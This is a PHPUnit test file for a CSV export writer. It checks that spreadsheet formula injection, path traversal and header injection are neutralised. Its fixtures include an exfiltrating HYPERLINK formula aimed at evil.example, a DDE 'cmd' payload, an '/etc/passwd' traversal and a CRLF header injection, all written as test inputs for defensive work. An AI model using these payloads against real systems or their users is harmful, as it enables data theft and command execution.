<?php
/**
 * CSV output must not execute in a spreadsheet.
 *
 * @package Oxysoft\OxyProfit
 */

declare(strict_types=1);

namespace Oxysoft\OxyProfit\Tests\Unit;

use Oxysoft\OxyProfit\Export\CsvWriter;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

#[CoversClass( CsvWriter::class )]
final class CsvWriterTest extends TestCase {

	/**
	 * @param string $value    Raw cell.
	 * @param string $expected What must be written.
	 * @param string $why      Why it matters.
	 */
	#[DataProvider( 'dangerous_cells' )]
	public function test_it_neutralises_formulas( string $value, string $expected, string $why ): void {
		$this->assertSame( $expected, CsvWriter::escape( $value ), $why );
	}

	/**
	 * @return array<string, array{string, string, string}>
	 */
	public static function dangerous_cells(): array {
		return array(
			'equals'                 => array(
				'=1+1',
				"'=1+1",
				'the classic formula start',
			),
			'hyperlink attack'       => array(
				'=HYPERLINK("http://evil.example/"&A1,"Click")',
				'\'=HYPERLINK("http://evil.example/"&A1,"Click")',
				'exfiltrates the neighbouring cell when clicked',
			),
			'command execution'      => array(
				"=cmd|'/c calc'!A1",
				"'=cmd|'/c calc'!A1",
				'has been a working attack against Excel',
			),
			'plus'                   => array( '+1+1', "'+1+1", 'plus starts a formula too' ),
			'at sign'                => array( '@SUM(A1)', "'@SUM(A1)", 'at sign starts a formula in some importers' ),
			'minus'                  => array( '-1+1', "'-1+1", 'minus starts a formula' ),
			'tab'                    => array( "\t=1+1", "'\t=1+1", 'a leading tab can carry a payload' ),
			'carriage return'        => array( "\r=1+1", "'\r=1+1", 'as can a carriage return' ),
			'leading space then eq'  => array( '  =1+1', "'  =1+1", 'spreadsheets skip leading spaces, so we cannot rely on them' ),
			'plain text'             => array( 'Blue T-shirt', 'Blue T-shirt', 'ordinary values are left alone' ),
			'text with an equals'    => array( 'A=B', 'A=B', 'only the first character starts a formula' ),
			'empty'                  => array( '', '', 'nothing to do' ),
			'number'                 => array( '42', '42', 'a positive number is safe' ),
		);
	}

	/**
	 * A negative amount is quoted, and that is on purpose: -5 and -5+cmd are
	 * the same shape, and a minus shown as text beats a formula that runs.
	 */
	public function test_a_negative_number_is_treated_as_dangerous(): void {
		$this->assertSame( "'-12.50", CsvWriter::escape( '-12.50' ) );
	}

	public function test_money_keeps_negative_numbers_numeric(): void {
		// The money helper exists so that amount columns stay numeric: it is not
		// user input and cannot carry a formula.
		$this->assertSame( '-12.50', CsvWriter::money( -1250 ) );
		$this->assertSame( '0.00', CsvWriter::money( 0 ) );
		$this->assertSame( '1234.56', CsvWriter::money( 123456 ) );
		$this->assertSame( '0.05', CsvWriter::money( 5 ) );
		$this->assertSame( '-0.05', CsvWriter::money( -5 ) );
	}

	public function test_money_respects_currencies_without_decimals(): void {
		$this->assertSame( '1025', CsvWriter::money( 1025, 0 ) );
	}

	public function test_money_respects_three_decimal_currencies(): void {
		$this->assertSame( '10.250', CsvWriter::money( 10250, 3 ) );
	}

	public function test_amounts_never_carry_a_thousands_separator(): void {
		// A separator turns the cell into text, or into a different number.
		$this->assertStringNotContainsString( ',', CsvWriter::money( 123456789 ) );
		$this->assertSame( '1234567.89', CsvWriter::money( 123456789 ) );
	}

	public function test_a_row_quotes_every_field_and_doubles_internal_quotes(): void {
		$row = CsvWriter::row( array( 'Say "hello"', 'plain', 42 ) );

		$this->assertSame( "\"Say \"\"hello\"\"\",\"plain\",\"42\"\r\n", $row );
	}

	public function test_a_comma_inside_a_field_does_not_split_it(): void {
		$this->assertSame( "\"Ferrara, Italy\"\r\n", CsvWriter::row( array( 'Ferrara, Italy' ) ) );
	}

	public function test_a_newline_inside_a_field_survives_quoted(): void {
		$this->assertSame( "\"line one\nline two\"\r\n", CsvWriter::row( array( "line one\nline two" ) ) );
	}

	public function test_null_becomes_an_empty_field_not_the_word_null(): void {
		$this->assertSame( "\"\",\"x\"\r\n", CsvWriter::row( array( null, 'x' ) ) );
	}

	public function test_a_file_starts_with_the_byte_order_mark(): void {
		$file = CsvWriter::file( array( 'a' ), array( array( 'b' ) ) );

		$this->assertSame( "\xEF\xBB\xBF", substr( $file, 0, 3 ), 'without it Excel on Windows mangles accents' );
	}

	public function test_a_file_can_be_written_without_the_mark(): void {
		$file = CsvWriter::file( array( 'a' ), array(), false );

		$this->assertSame( "\"a\"\r\n", $file );
	}

	public function test_a_file_has_a_header_and_one_line_per_row(): void {
		$file = CsvWriter::file( array( 'name', 'profit' ), array( array( 'A', '1.00' ), array( 'B', '2.00' ) ), false );

		$this->assertSame( 3, substr_count( $file, "\r\n" ) );
	}

	public function test_a_dangerous_product_name_is_neutralised_in_a_real_row(): void {
		$file = CsvWriter::file(
			array( 'product', 'profit' ),
			array( array( '=cmd|\' /c calc\'!A1', CsvWriter::money( 1250 ) ) ),
			false
		);

		$this->assertStringContainsString( '"\'=cmd', $file );
		$this->assertStringContainsString( '"12.50"', $file );
	}

	// ------------------------------------------------------------- filenames.

	public function test_a_filename_cannot_escape_a_directory(): void {
		$name = CsvWriter::filename( '../../etc/passwd', '2026-08-11' );

		$this->assertStringNotContainsString( '..', $name );
		$this->assertStringNotContainsString( '/', $name );
	}

	public function test_a_filename_cannot_break_the_header(): void {
		$name = CsvWriter::filename( "orders\r\nX-Injected: 1", '2026-08-11' );

		$this->assertStringNotContainsString( "\r", $name );
		$this->assertStringNotContainsString( "\n", $name );
	}

	public function test_a_filename_keeps_something_readable(): void {
		$this->assertSame( 'oxyprofit-orders-2026-08-11.csv', CsvWriter::filename( 'orders', '2026-08-11' ) );
	}

	public function test_a_filename_survives_a_name_with_nothing_usable_in_it(): void {
		$this->assertSame( 'oxyprofit-export-2026-08-11.csv', CsvWriter::filename( '???', '2026-08-11' ) );
	}
}
